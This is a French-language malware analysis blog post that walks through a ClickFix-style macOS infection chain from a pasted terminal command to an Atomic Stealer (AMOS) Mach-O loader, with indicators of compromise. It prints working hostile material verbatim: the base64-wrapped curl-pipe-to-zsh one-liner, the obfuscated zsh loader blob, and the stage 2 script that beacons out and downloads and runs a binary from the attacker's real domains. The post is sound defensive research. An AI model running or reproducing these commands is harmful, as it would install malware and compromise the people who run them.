---
title: "AMOS : anatomie d'une chaîne d'infection macOS"
date: 2026-08-10 12:00:00 +0200
description: "Vous pensiez avoir trouvé une version crackée de la suite Adobe Creative Cloud et vous vous retrouvez avec une machine infectée. Voici l'analyse d'une chaîne d'infection macOS qui se termine par Atomic Stealer (AMOS)."
tags: [macos, malware, forensics, reverse, infostealer, amos]
draft: false
lang: fr
ref: analyzing-amos-stealer-campaign
permalink: /fr/articles/analyzing-amos-stealer-campaign/
---

# Introduction

Cet article suit une chaîne d'infection macOS complète, d'une seule ligne de shell collée dans un terminal jusqu'au payload compilé qui l'attend au bout. Il y a quatre stages, chacun avec sa propre saveur d'obfuscation, et j'ai essayé d'expliquer non seulement ce que chacun fait mais pourquoi il a été construit ainsi. Le dernier stage est là où ça devient vraiment intéressant : un Mach-O signé ad-hoc qui cache chaque chaîne qu'il utilise, embarque sa propre stack cryptographique, et lie sa clé de déchiffrement à l'intégrité de son propre code.

# Sommaire

- [Contexte](#contexte)
- [Stage 0 - Exécution de la commande du faux installeur](#stage-0---exécution-de-la-commande-du-faux-installeur)
- [Stage 1 - Loader zsh obfusqué](#stage-1---loader-zsh-obfusqué)
- [Stage 2 - Beacon et récupération du payload](#stage-2---beacon-et-récupération-du-payload)
- [Stage 3 - Le payload Mach-O](#stage-3---le-payload-mach-o)
- [Identifier le payload - Atomic Stealer (AMOS)](#identifier-le-payload---atomic-stealer-amos)
- [Conclusion](#conclusion)
- [Indicateurs de compromission](#indicateurs-de-compromission)

# Contexte

Les faux installeurs sont actuellement l'un des moyens préférés pour distribuer du malware. Il suffit de regarder le guide d'installation de [*Claude Code*](https://code.claude.com/docs/en/quickstart) pour voir à quel point il est facile de pousser du malware depuis un domaine qui imite un nom légitime. Si vous voulez creuser ce pattern précis, je recommande la lecture de cet [article](https://www.trendmicro.com/fr_fr/research/26/e/installfix-and-claude-code.html).

![0 days without somebody getting pwned by fake installers](/assets/img/analyzing-amos-stealer-campaign/cover.png)

L'exemple présenté ici est légèrement différent. Quelqu'un que je connais cherchait une version crackée de l'un des outils de la suite Adobe Creative Cloud (c'est une mauvaise idée, s'il vous plaît ne faites pas ça). On m'a dit que la méthode d'installation était vraiment simple : une seule commande à coller dans le terminal. Par chance la personne ne l'a jamais exécutée, donc j'ai récupéré une copie propre du point d'entrée. J'ai décidé de reverser la chaîne d'infection pour montrer concrètement ce que ce simple collage lui aurait coûté.

Ce pattern de livraison a un nom : **ClickFix**. Le site dit au visiteur de copier une commande et de la coller dans le Terminal, généralement présentée comme un correctif, une étape d'activation ou un captcha. La victime effectue l'exécution elle-même, ce qui veut dire : pas d'invite de téléchargement, pas d'avertissement au double-clic, et pas d'installeur à passer au crible par le système d'exploitation.

> Souvenez-vous d'une chose : tout le monde n'est pas expert en cybersécurité. Dans ce genre de situation il est important de ne pas condamner ni se moquer des gens qui tombent dans ces pièges. Sensibilisez en expliquant les risques, et faites-le toujours avec une approche positive.

# Stage 0 - Exécution de la commande du faux installeur

Le point d'entrée collé dans le Terminal par la victime :

```bash
curl -s $(echo "aHR0cHM6Ly9oYXZlbi0xMC5jb20vY3VybC9mYWZiZTY4OTI0M2VmMmJjMjU2M2E5ZmFiNTBiMTUyMTJiMDc3YmFjYTI0MjdjMzI1MGI5YjQ5YzAzNGUwYWFk" | openssl base64 -d -A) | zsh
```

Une fois décodé, le blob n'est que l'adresse d'où vient le script :

```
https://haven-10.com/curl/fafbe689243ef2bc2563a9fab50b15212b077baca2427c3250b9b49c034e0aad
```

Trois choses dans ce one-liner sont délibérées :

- **L'URL est enveloppée en base64.** Ça vise l'humain, pas la stack de sécurité : la victime colle une ligne où aucun domaine n'est visible, donc il n'y a rien qui a l'air suspect ni rien à chercher avant d'appuyer sur Entrée. N'importe quel outillage qui prend la peine de décoder le base64 voit toujours l'URL, donc c'est de l'obfuscation, pas de l'évasion.
- **`openssl base64 -d -A` plutôt que `base64 -d`.** Le flag `-A` permet à `openssl` d'avaler tout le blob sur une seule ligne, ce qu'`openssl` refuse autrement. Ça garde aussi la commande à l'écart du pattern `base64 -d` plus couramment surveillé, bien que les deux soient trivialement détectables si vous cherchez l'un ou l'autre.
- **`curl | zsh`.** Le script est pipé directement dans le shell, donc il n'atterrit jamais sur le disque et l'antivirus on-access n'a aucun fichier à scanner. Le flag `-s` supprime la barre de progression, donc le terminal reste silencieux et la victime ne voit rien qui ressemble à un téléchargement.

Le chemin `/curl/<64-hex>` ressemble à un token par victime plutôt qu'à un nom de fichier statique. Je n'ai pas pu le confirmer sans un second échantillon, mais sa forme, plus les en-têtes de tracking qu'on verra au stage 2, vont dans ce sens.

---

# Stage 1 - Loader zsh obfusqué

Le serveur renvoie un script zsh. Environ 95% de celui-ci ne fait absolument rien :

```bash
# code mort : résultat jamais utilisé
w9sqdyo1pi29="$(sw_vers -productVersion 2>/dev/null)"
zzyr74=$(uname -s 2>/dev/null)

# padding d'entropie/timing, aucun effet de bord
pcoy=0
while [ $pcoy -lt 2 ]; do
  : "$((RANDOM % 256))"
  pcoy=$((pcoy+1))
done

# jamais appelée
check_integrity_w21() {
  local x944=0
  [ -d "$HOME" ] && x944=1
  return $x944
}

# blob leurre : jamais référencé par aucune ligne du script
v6ldfsx0=$(cat <<'_EOF_'
eZaXej72XasO2204IR1Kw+sl4G7BBK+ACpSUGrfgO7zdkelIWRdgPk5kagnT
_EOF_
)
```

Ce padding mérite une seconde d'attention, car c'est ce qui donne au script un air occupé pour un analyste qui le survole. Rien ici n'a d'effet de bord : les résultats de `sw_vers` et `uname` sont assignés et jamais lus, la boucle ne brûle que deux itérations de `$RANDOM`, et la fonction n'est jamais appelée.

Le blob est la partie la plus convaincante, donc ça vaut le coup de le décoder réellement. Il donne 45 octets sans magic bytes, sans chaînes lisibles et sans structure d'aucune sorte, et aucune ligne du script ne référence jamais `v6ldfsx0`. Il est là pour vous faire perdre votre temps.

La partie fonctionnelle fait trois lignes : un blob gzippé puis base64é, décompressé dans une variable et passé à `eval`.

```bash
zt070w=$(openssl base64 -d <<'PAYLOAD_END' | gunzip
H4sIAAAAAAAC/6xTXU/bShB996/Ym2vFRFe+mVl7dwlqkAptRaBVafkoVCuhEDuJiWPHsU3shPz3
andNCW0f+7CSZ+fMObMzx//+072Pku46n1pWmgalR4ezvO637L0oIG5J6GE3CB+7SRnHnZYVzItq
vJolQU8h8jofFTFxEzJd/T8P53m0DncLyNMTCUfTlECnZc1YTTErRn3h0Z71kE9XVPiT6bi/LwS1
rJgvFwXt23uLZZQUY+JIZCCR+81R354EQSUwoY/O+yiRc4k+k8i4BMZMzFCiT/U9MJX3JOoaZmp1
HWgcNPeaQ2vRpt4zmiqv7nijIUSDfdFVdSCY4dTcnuFSed93OlbK79ny1fM0PWvkFMTeaNCWuOP8
grg+cd1RmiThqHCLaB6mZUEYcd35sNIxQSDuDTn/fHFJ3BPilHm4PCBvJ4PqenGbngyhEiwUkBSn
UXJ1e/7l/bqXZ/vHD1/j62CVnXx0P32o786rASwcXX9URnEweKcpsuro+717mZwFd6fLFMLFUZ2U
V3B3NVxNzx6Oa1j5ePOtHgwc0rI3ZnfbFnnzsvodF9DDNpK2lY2qePhXNgwcJXD442ZBj1ONFiV6
KJFSicg0HsGXCF4zci5RoERULhGGg3oS9NbUN5eIvlqNRE9IBBWDwdPm+L5Eqg4zvYIw/Mp5jBp+
tWLVBxfmjR6VwE3f5o2ecdtPpz27yG/erl3kdKzp4zrLJrvzM3jfuFfP43lmzPTNm29OnY615HFv
/Gr8Al4kjPGdjjWLonLym1EVq1LR/85rs6bE3pjetsTemC1vSbtN7I2W3BJ3tAPRCS2yJf9Vvyaa
wLIOiL2JaG8+y4IaDvqw1TcFTehjtdLxjwAAAP//U/+dAboEAAA=
PAYLOAD_END
)
eval "${zt070w}"
```

Le préfixe `H4sI` est l'apparence du magic gzip `1f 8b 08` une fois encodé en base64, ce qui est un moyen rapide de repérer un payload compressé dans un script sans rien décoder. Extraire ce blob et inverser les deux couches donne le stage 2.

---

# Stage 2 - Beacon et récupération du payload

Le script décompressé utilise une approche d'obfuscation différente. Chaque chaîne, y compris les noms de commandes, est construite à l'exécution à partir d'échappements octaux `printf`, donc greper le fichier à la recherche d'une URL, d'un domaine ou même de `curl` ne renvoie rien :

```bash
oodu32aksy="$(id -u 2>/dev/null)"
dmtxfwknd9="$(sysctl -n hw.memsize 2>/dev/null || echo 0)"

l6rpt2=$(printf '\150\164\164\160\163\072\057\057\150\141\166\145\156...')
o6b5r=$(printf '\143\165\162\154')
${o6b5r} -fsS -4 --connect-timeout 5 --max-time 10 -X POST \
  -H 'user: AgIxVpYoHa0x75e70ntJinUYPQEz9sq8CjRlVdwqHL-MFy_PxI0p' \
  -H 'BuildID: AgIqxBZb-TnKd_Jro0epBynuU0_UawhKjCy0w41XWyII' \
  "${l6rpt2}" </dev/null >/dev/null 2>&1 &

qcxla2=$(printf '\150\164\164\160\163\072\057\057\150\141\166\145\156\055\061\060...')
hvzqqg=$(printf '\057\164\155\160\057\150\145\154\160\145\162')
r6l9f=$(printf '\170\141\164\164\162')
kiiug=$(printf '\143\150\155\157\144')
${o6b5r} -o ${hvzqqg} ${qcxla2} && ${r6l9f} -c ${hvzqqg} && ${kiiug} +x ${hvzqqg} && ${hvzqqg}
```

L'encodage est uniforme, donc chaque chaîne échappée du fichier se résout en une passe :

```
https://haven-vibe.com/api/metrics/run?event=pasted
curl
https://haven-10.com/2kqYRM0DCrnyJgoS4gVLl_FHJRRdTUhGCbjyuYwpZ6c/kis/update
/tmp/helper
xattr
chmod
```

En les resubstituant on obtient la version lisible du stage 2 :

```bash
id -u                      # assigné à une variable, jamais utilisé ensuite
sysctl -n hw.memsize       # pareil

# 1. Beacon
curl -fsS -4 --connect-timeout 5 --max-time 10 -X POST \
  -H 'user: AgIxVpYoHa0x75e70ntJinUYPQEz9sq8CjRlVdwqHL-MFy_PxI0p' \
  -H 'BuildID: AgIqxBZb-TnKd_Jro0epBynuU0_UawhKjCy0w41XWyII' \
  "https://haven-vibe.com/api/metrics/run?event=pasted" &

# 2. Téléchargement et exécution du stage 3
curl -o /tmp/helper "https://haven-10.com/2kqYRM0DCrnyJgoS4gVLl_FHJRRdTUhGCbjyuYwpZ6c/kis/update" \
  && xattr -c /tmp/helper \
  && chmod +x /tmp/helper \
  && /tmp/helper
```

Ce qu'il fait réellement, dans l'ordre :

1. **Deux valeurs d'hôte sont collectées, puis ignorées.** `id -u` donne l'UID courant et `sysctl -n hw.memsize` donne la quantité de RAM. Ce sont les deux briques classiques d'un contrôle de privilège et d'un contrôle de VM/sandbox, donc c'est tentant d'étiqueter cette section « recon ». Mais dans cet échantillon les résultats sont stockés dans `oodu32aksy` et `dmtxfwknd9` et jamais relus : rien ne branche dessus et aucune valeur n'est envoyée au serveur. Fonctionnellement elles appartiennent au code mort du stage 1, et le fait que le même idiome de padding apparaisse dans les deux stages suggère un générateur partagé. Deux lectures sont possibles : soit l'opérateur a gardé les appels de recon mais retiré la logique qui s'en servait, soit ce sont de purs leurres destinés à faire chasser à l'analyste une routine de fingerprinting qui n'existe pas.
2. **Beacon.** Un POST vers `haven-vibe.com` sans corps, backgroundé avec `&` et complètement muselé (`</dev/null >/dev/null 2>&1`). Le paramètre `event=pasted` est de la télémétrie opérateur confirmant que le collage ClickFix a bien eu lieu, tandis que les en-têtes `user` et `BuildID` ressemblent à des tokens de tracking par victime et par campagne/affilié. `-fsS` le garde discret mais échoue proprement sur une erreur HTTP, `-4` force IPv4 pour éviter une résolution dual-stack lente, et le serrage `--connect-timeout 5 --max-time 10` garantit qu'un hôte de télémétrie injoignable ne peut pas bloquer l'infection. À noter : le domaine du beacon n'est pas le domaine du payload, donc télémétrie et livraison reposent sur des infrastructures séparées et peuvent être démantelées indépendamment.
3. **Téléchargement.** Le stage 3 est écrit dans `/tmp/helper`.
4. **`xattr -c` sur le fichier déposé.** C'est généralement décrit comme un bypass de Gatekeeper, et c'est l'intention, mais le détail compte ici : `curl` ne pose pas `com.apple.quarantine`. Cet attribut est appliqué par les applications qui l'activent via `LSFileQuarantineEnabled`, c'est-à-dire les navigateurs et clients mail, pas les téléchargeurs en ligne de commande. Donc cet appel efface presque certainement un attribut qui n'a jamais été posé. C'est du boilerplate défensif, réutilisé depuis une chaîne où le fichier arrivait bien via une application qui met en quarantaine. À noter aussi que `-c` retire *tous* les attributs étendus, pas seulement celui de quarantaine.
5. **Exécution.** Chaque étape est chaînée avec `&&`, donc le binaire ne tourne que si le téléchargement, l'appel `xattr` et le `chmod` ont tous réussi.

Puisque `xattr -c` est un no-op ici, il ne nous dit rien sur ce qu'est réellement le stage 3. `chmod +x` suivi d'une exécution directe est cohérent avec un exécutable compilé, mais un script avec un shebang serait lancé exactement de la même manière. Le seul moyen de trancher était de récupérer le fichier, ce qui fait l'objet de la section suivante.

---

# Stage 3 - Le payload Mach-O

J'ai récupéré le fichier depuis l'hôte de distribution et l'ai analysé sans jamais l'exécuter. Tout ce qui suit vient des en-têtes Mach-O, du désassemblage, et du rejeu de l'arithmétique propre au binaire dans un émulateur CPU, ce qui suffit à reconstruire les chaînes qu'il cache sans laisser une seule instruction tourner sur un vrai processus macOS.

J'ai depuis soumis l'échantillon à VirusTotal, donc si vous voulez le récupérer vous-même, vérifier le taux de détection actuel, ou pivoter dessus, il est disponible [ici](https://www.virustotal.com/gui/file/2546ca39aaf50e6f1e86072ac132928a315b5c3b4f0faffe21d8c93456aeef4e).

Carte d'identité :

| Propriété              | Valeur                                                                       |
| ---------------------- | ---------------------------------------------------------------------------- |
| Type                   | Binaire universel Mach-O, deux slices (x86_64 et arm64)                      |
| Signature              | Signé ad-hoc (`CS_ADHOC`), pas de Team ID, pas d'entitlements, **non notarisé** |
| Identifiant de signature | `setup-2345e5dcbb6d6682548b8830d6c9194095c6b87b`                           |
| Bibliothèques liées    | `libSystem.B.dylib`, `libc++.1.dylib`                                        |
| Construit avec         | SDK 26.2.0, macOS minimum 11.0 (arm64) et 10.15 (x86_64)                     |
| Symboles               | Strippés                                                                      |

Deux choses sautent aux yeux immédiatement. L'identifiant de signature commence par `setup-`, ce qui colle joliment à l'histoire du faux installeur, et le fichier n'est que signé ad-hoc. Ça veut dire qu'aucun certificat Apple Developer n'a jamais été impliqué, donc sur un téléchargement normalement mis en quarantaine Gatekeeper refuserait de l'exécuter d'emblée. Ça ne marche ici que parce que le fichier arrive via `curl`, qui n'applique jamais l'attribut de quarantaine en premier lieu. Le `xattr -c` du stage 2 protège un scénario dont l'opérateur n'a plus besoin.

## Un binaire qui ne contient quasiment aucune chaîne

La table d'imports a treize entrées une fois qu'on écarte `dyld_stub_binder`, que le linker ajoute à chaque binaire. C'est remarquablement peu pour un payload fonctionnel :

```
__chkstk_darwin   __stack_chk_fail   __stack_chk_guard   _dyld_get_image_header
bzero             dlsym              free                getenv
getsectiondata    malloc             memcpy              pthread_main_np
strstr
```

Il n'y a pas de réseau, pas d'API fichier, pas d'API processus. Tout ce dont le payload a réellement besoin est résolu à l'exécution via `dlsym`, donc rien d'incriminant n'apparaît dans la table d'imports pour qu'un scanner statique le signale.

La situation des chaînes est encore plus extrême. Toute la section `__TEXT.__cstring` fait **14 octets de long**, et elle contient exactement deux chaînes : `__TEXT` et `__text`. C'est tout le contenu littéral du binaire. Chaque autre chaîne, y compris chaque nom d'API passé à `dlsym`, est assemblée sur la pile octet par octet via des chaînes d'opérations de multiplication, addition et xor, puis effacée avec une boucle de zéros dès que l'appel retourne. Un dump mémoire pris quelques instructions plus tard ne trouverait rien.

Le reste des données vit dans `__DATA_CONST.__const`, qui fait 79 304 octets à une entropie de 7,998 sur 8. Les 208 premiers octets contiennent du matériel de clé, stocké en clair mais indistinguable du bruit parce que les hashes et les sels ressemblent à du bruit. Tout ce qui suit est du chiffré, uniformément, jusqu'au dernier octet.

## Les constantes SHA-256, coupées en deux

Le binaire a deux entrées `__mod_init_func`, donc deux fonctions tournent avant même qu'on atteigne `main`. Les deux font la même chose : elles parcourent un nombre fixe d'octets et reconstruisent une table dans `__bss` en additionnant deux tables sources distinctes, 32 bits à la fois.

Reconstruire les deux à la main donne la réponse. L'une produit 32 octets qui sont le **vecteur d'initialisation de SHA-256** (`6a09e667`, `bb67ae85`, etc.), l'autre produit 256 octets qui sont les **constantes de ronde de SHA-256**, tournées à gauche de 44 positions.

C'est un petit détail mais malin. Pas mal de règles YARA et de plugins d'identification crypto cherchent `0x6a09e667` ou `0x428a2f98` posés dans une section de données. Ici aucune de ces valeurs n'existe où que ce soit dans le fichier. Elles ne prennent naissance qu'en mémoire, après que le loader a déjà rendu la main aux constructeurs, et même là les constantes de ronde sont tournées pour que la table ne commence pas là où une signature l'attendrait.

## La stack crypto, faite main

Ces constantes alimentent une stack cryptographique complète que l'auteur a écrite de zéro plutôt que d'appeler CommonCrypto, ce qui aurait figuré dans la table d'imports. Cinq routines font tout le boulot :

| Adresse        | Rôle                 | Comment elle s'identifie                                                   |
| -------------- | -------------------- | --------------------------------------------------------------------------- |
| `0x100006914`  | Compression SHA-256  | consomme les deux tables reconstruites par les constructeurs                |
| `0x10000676c`  | SHA-256              | la fonction appelée avec la section `__text`                                |
| `0x1000063ac`  | HMAC-SHA256          | `movi v0.16b, 0x36` et `movi v1.16b, 0x5c`, les constantes ipad et opad     |
| `0x100006c7c`  | Générateur de keystream | prend un index de bloc et écrit ce nombre d'octets de keystream          |
| `0x1000044e0`  | Vérification de tag  | encrypt-then-MAC, renvoie 1 quand le tag correspond                         |

La fonction HMAC est appelée 3 116 fois en une seule exécution. Quatre de ces appels sont de la dérivation de clé, et l'un d'eux utilise une clé toute à zéro, ce qui est la convention HKDF-Extract. Les autres **3 112 sont chaînés** : le premier hashe le sel suivi d'un compteur big-endian de 1, et chaque appel ensuite hashe la sortie du précédent. C'est la boucle interne de PBKDF2-HMAC-SHA256, avec un compte d'itérations de 3 112.

Mis bout à bout, le payload embarque son propre AEAD : PBKDF2 pour étirer la clé, un keystream en mode compteur basé sur HMAC pour la confidentialité, et un tag HMAC pour l'intégrité. Pas d'AES, pas de ChaCha, rien d'emprunté au système. Tout est bâti sur le cœur SHA-256 dont ils ont pris la peine de cacher les constantes.

## La suite anti-analyse

Récupérer les chaînes de la pile donne la liste complète de ce que le payload vérifie avant de faire quoi que ce soit. Elle est longue, et clairement maintenue par quelqu'un qui suit l'outillage.

Variables d'environnement, lues via `getenv` :

```
DYLD_INSERT_LIBRARIES    DYLD_FORCE_FLAT_NAMESPACE   DYLD_PRINT_LIBRARIES
DYLD_PRINT_INITIALIZERS  DYLD_PRINT_BINDINGS         DYLD_IMAGE_SUFFIX
MallocStackLogging       MallocStackLoggingNoCompact NSZombieEnabled
```

Nom du processus parent, obtenu avec `getppid` puis `proc_pidpath`, et comparé à :

```
lldb          debugserver   lldb-rpc-server   frida-server   frida-trace
hopper        radare2       /r2               cutter         ghidra
x64dbg        binaryninja   gdb               class-dump     mitmproxy
Charles       Proxyman      objection         jtool2         dtrace
fs_usage
```

Chaque bibliothèque chargée dans le processus, énumérée avec `_dyld_image_count` et `_dyld_get_image_name`, comparée à :

```
frida     Frida       FridaGadget   substrate   Substrate   MobileSubstrate
SBInjector  libcycript  libReveal   RevealServer  Dobby     fishhook
Cycript   SSLKillSwitch
```

Un contrôle de debugger qui n'utilise pas l'API évidente. Au lieu d'appeler `ptrace` ou `sysctl` par leur nom, il passe par l'interface `syscall` brute avec le numéro d'appel 202, demande au noyau sa propre structure `kinfo_proc`, et teste le bit `P_TRACED` dans `p_flag`.

Un contrôle de timing basé sur `mach_absolute_time`, normalisé via `mach_timebase_info` pour qu'il se comporte pareil sur Intel et Apple Silicon.

Et enfin un contrôle de virtualisation qui interroge `hw.model`, `machdep.cpu.brand_string`, `kern.hostuuid` et `kern.hv_vmm_present`, puis parcourt aussi le registre IOKit, construit une chaîne de profil en minuscules à partir des résultats, et y cherche :

```
qemu      vmware      kvm         virtual machine      virtualmac
(virtual) chip: unknown           processor name: unknown
intel core 2
```

Ce dernier bloc contient la trouvaille la plus immédiatement utile pour les défenseurs. À côté des mots-clés génériques de virtualisation, la liste contient quatre numéros de série de machines spécifiques et un UUID matériel spécifique :

```
zf4dtjrdmf     z31fhxyq0j     c07t508tg1j2     c02tm2zbhx87
16419285-2711-56f7-a9ed-f41e752e1009
```

Ce ne sont pas des patterns génériques, ce sont des machines individuelles. Quelqu'un a soumis cette famille de malware à une sandbox ou à un service d'analyse, l'opérateur l'a remarqué, a collecté les identifiants matériels des machines qui l'ont fait, et les a codés en dur dans le build pour que ces hôtes précis ne revoient jamais le payload. Si vous faites tourner une sandbox et qu'une de ces valeurs correspond à la vôtre, vous êtes grillé et ça vaut le coup de les faire tourner.

## La détection n'arrête pas le malware, elle casse la clé

C'est la partie que j'ai trouvée vraiment maligne, et c'est la raison pour laquelle patcher les contrôles ne marche pas.

Dans la plupart des malwares, un contrôle anti-analyse se termine par un branchement : si un debugger est trouvé, sortir. Vous pouvez déjouer ça en inversant le saut. Ici, rien de tel. Chaque contrôle qui se déclenche XOR plutôt une constante distincte dans un unique mot de flags tenu sur la pile. L'exécution continue normalement dans les deux cas, et il n'y a aucune différence visible dans le flot de contrôle.

Ce mot de flags est ensuite replié dans la clé de déchiffrement tout à la fin. La clé fait 36 octets et est construite en deux moitiés :

```
clé = [ 4 octets dérivés des flags de détection ]
    + [ SHA-256( section __TEXT.__text du binaire )  XOR  constante_embarquée ]   (32 octets)
```

Deux conséquences découlent de cette construction.

D'abord, le binaire hashe son propre code exécutable et utilise le digest comme matériel de clé. Change un seul octet de la section de code, que ce soit en patchant un contrôle anti-debug ou en laissant un debugger écrire un breakpoint logiciel dans une copie sauvegardée, et la clé change avec. Le payload déchiffre alors en charabia.

Ensuite, si un quelconque contrôle d'environnement se déclenche, le mot de flags n'est plus zéro et la clé est de nouveau fausse. Pas de message d'erreur, pas de sortie anticipée, rien sur quoi poser un breakpoint. Le malware produit simplement du bruit et ne fait rien, et l'analyste se retrouve à fixer un programme qui semble marcher mais ne révèle jamais rien. Obtenir le vrai plaintext exige un environnement réellement propre plutôt qu'un environnement qu'on a fait paraître propre.

Cette `constante_embarquée` mérite un regard de plus près, car elle n'est pas arbitraire. Hasher la section de code moi-même et la comparer aux 32 octets stockés à `0x10000c070` donne une correspondance exacte :

```
sha256(__TEXT.__text)   = ccf64bd8006497c59ed49c7da3a581d1d7a8ad880d684dcdd59b5944e33be031
constante stockée        = ccf64bd8006497c59ed49c7da3a581d1d7a8ad880d684dcdd59b5944e33be031
```

Le binaire embarque son propre hash de code attendu. Le XOR du hash calculé contre celui stocké donne donc 32 octets nuls sur un échantillon intact, et quelque chose d'imprévisible sur un échantillon patché. C'est une façon très propre de bâtir le contrôle d'intégrité dans la clé plutôt que dans une comparaison qu'on pourrait sauter, et c'est agréable de pouvoir prouver le design plutôt que de l'inférer du désassemblage.

Il y a un effet de bord que l'auteur n'a peut-être pas voulu. Puisque le self-hash ne contribue rien du tout quand il passe, et qu'aucune valeur spécifique à l'hôte n'entre jamais dans la dérivation, la clé est identique sur chaque machine propre. Elle n'est pas par victime, contrairement aux tokens des stages précédents.

## Ce qu'il fait sur une machine propre

Quand tous les contrôles passent, la séquence est courte et très délibérée :

1. Il alloue un buffer avec `mmap`, puis appelle **`mlock`** dessus. Ça épingle les pages en mémoire physique pour que le payload déchiffré ne puisse jamais être écrite en swap, ce qui veut dire qu'elle ne peut pas être récupérée plus tard depuis le fichier de swap. C'est de l'anti-forensics appliqué au disque qu'il ne touche jamais.
2. Il déchiffre le payload dans ce buffer verrouillé.
3. Il appelle `dlopen` sur `/System/Library/Frameworks/Carbon.framework/Carbon`.
4. Il appelle `TransformProcessType` avec `kProcessTransformToUIElementApplication`, ce qui retire le processus du Dock et du sélecteur d'applications.
5. Il résout `OpenDefaultComponent`, `AECreateDesc`, `OSALoad`, `OSAExecute`, `OSADispose` et `CloseComponent`, ouvre le composant `'osa '` / `'scpt'` par défaut, et exécute un AppleScript compilé **à l'intérieur de son propre processus**.
6. Il remet le buffer à zéro, le déverrouille et le démappe.

Le point 5 est celui sur lequel il vaut la peine de s'arrêter. Exécuter de l'AppleScript depuis un malware se fait normalement en lançant `osascript`, ce qui est bruyant : ça crée un processus enfant avec un nom bien connu, et tous les EDR du marché le guettent. Passer directement par l'API du composant OSA signifie que le script s'exécute dans le binaire déjà en cours. Pas de processus enfant, pas d'`osascript` dans l'arbre des processus, et pas de ligne de commande à logger. De l'extérieur, tout ce que vous voyez c'est un processus non signé depuis `/tmp` qui a ouvert Carbon.

## L'AppleScript lui-même

Le script déchiffré fait 194 octets et se décode proprement. Il porte un en-tête `FasdUAS 1.101.10` valide au début et le marqueur de fin `FADEDEAD` à la fin, ce qui me permet de savoir que le déchiffrement était correct de bout en bout et pas seulement au début.

Son contenu, en revanche, est décevant :

```
FasdUAS 1.101.10 ... .aevtoappnull ... .aevtoappnull ... ascr ... FADEDEAD
```

Il n'y a pas un seul littéral de chaîne dedans. Pas de `do shell script`, pas d'URL, pas de chemin de fichier, pas de `tell application`. Structurellement c'est un gestionnaire `on run` vide, ce qui veut dire qu'écrit tel quel il ne fait absolument rien.

Je vois deux lectures honnêtes. Soit c'est une sonde de capacité, où le loader vérifie que l'exécution d'AppleScript en process fonctionne et que le processus a les permissions nécessaires avant de s'engager dans quoi que ce soit de bruyant, soit l'échantillon que j'ai récupéré est un build multi-stage où le vrai script est livré séparément. Ce qui ressort de la section chiffrée plus bas fait pencher légèrement vers la seconde, mais pas assez pour que je tranche.

## Récupérer la clé, et ce qu'elle ouvre

Une fois la stack cryptographique comprise, la clé elle-même peut être extraite directement de la dérivation plutôt que devinée. Les valeurs sont courtes :

```
clé   = c556988b suivi de 32 octets nuls      (36 octets au total)
sel   = a967a8dc507282aaa53e8498c3b6606cb4308ff0efdb74cd7e1a42f99cb4e539
```

Les 32 octets nuls finaux sont le contrôle de self-hash qui passe, exactement comme décrit plus haut. Toute l'entropie restante tient dans ces quatre premiers octets.

Avec la clé et le sel, toute la construction peut être réimplémentée de façon indépendante et elle reproduit le keystream du malware octet pour octet. Ça vaut le coup de le dire clairement, car ça veut dire que l'AppleScript peut être déchiffré hors ligne, à partir du fichier seul, sans émulation et sans rien faire tourner. L'en-tête `FasdUAS` ressort intact.

La disposition de la section s'avère simple. Les offsets ci-dessous sont des offsets fichier dans la slice arm64 ; ajoutez `0x100000000` pour obtenir l'adresse virtuelle qui apparaît dans le désassemblage.

| Offset          | Contenu                                                          |
| --------------- | ---------------------------------------------------------------- |
| `0xc040`        | seed de 8 octets, première entrée de la dérivation               |
| `0xc070`        | 32 octets `SHA-256(__TEXT.__text)` attendu                       |
| `0xc090`        | clé racine de 32 octets                                          |
| `0xc0b0`        | sel PBKDF2 de 32 octets                                          |
| `0xc0d0`        | 64 octets, but non identifié                                     |
| `0xc110`        | L'AppleScript, 194 octets de chiffré                             |
| `0xc1d2`        | Tag d'authentification associé                                   |
| `0xc1f2` et suivants | Environ 79 Ko, haute entropie, rien de récupérable          |

## Ce que je n'ai pas réussi à obtenir

Je veux être explicite sur là où cette analyse s'arrête, car la partie intéressante est aussi celle que je n'ai pas pu finir.

J'ai généré un demi-méga de keystream, qui couvre 16 384 indices de bloc, et balayé toute la section de 79 304 octets contre chacun d'eux à la recherche de structure : magics Mach-O et fat, gzip, `bplist00`, en-têtes plist et XML, shebangs, URL, chemins macOS courants, noms de fichiers keychain et cookies. Sur tout cet espace de recherche il y a eu exactement **un** vrai hit, et c'était l'AppleScript que j'avais déjà. Un magic Mach-O a bien matché plus loin, mais les octets qui suivent sont du bruit, et un seul faux match est à peu près ce à quoi vous vous attendriez d'un pattern de quatre octets sur une recherche de cette taille.

Donc la conclusion est plus forte que « le reste est verrouillé derrière des conditions d'exécution ». Chaque autre blob est **indépendamment keyé**, et ces clés ne sont pas dans le fichier. Le binaire tel que livré ne peut pas déchiffrer ses propres données restantes.

Ça recadre ce qu'est cet échantillon. Toute sa durée de vie process est : lancer les contrôles, déchiffrer un blob de 194 octets, exécuter un AppleScript vide dans son propre processus, retourner de `main`, sortir. Rien d'autre n'arrive.

Deux lectures encore, et cette fois je penche vers la première. Soit le matériel de clé restant arrive du C2, ce qui voudrait dire qu'un binaire capturé est délibérément sans valeur à lui seul et que l'opérateur peut révoquer chaque échantillon simplement en coupant le serveur, soit les 79 Ko sont du poids mort leurre (decoy) embarqué pour faire paraître le payload substantiel. Vu le soin dépensé sur tout le reste de ce binaire, un design délibéré semble bien plus probable que 79 Ko de padding.

Dans un cas comme dans l'autre, le point pratique à retenir pour quiconque regarde cette famille, c'est que le fichier seul ne livrera pas son payload, aussi propre que soit votre environnement d'analyse. Il faudrait capturer l'échange de clé, ce qui veut dire attraper l'échantillon en live sur une machine qui passe tous les contrôles, avec une capture réseau complète qui tourne.

## Ce qu'en font les scanners

VirusTotal découpe le binaire universel en ses deux slices et scanne chacune : **2 sur 62** pour l'arm64, **1 sur 62** pour la x86_64. Effectivement indétecté, ce qui est tout l'intérêt de tout ce qui précède. Un scanner a besoin de quelque chose à matcher, et ce binaire a supprimé tous les candidats.

L'exécution en sandbox automatisée est encore plus instructive. Verdict : **1 sur 100, non malveillant**. Tout ce qu'elle a signalé avec un quelconque poids est une propriété statique du fichier, la signature ad-hoc, le binaire fat, la section à haute entropie, tout ce qui est ressorti des en-têtes plus tôt sans rien exécuter. Elle n'a rapporté aucun comportement observé, car il n'y en avait aucun.

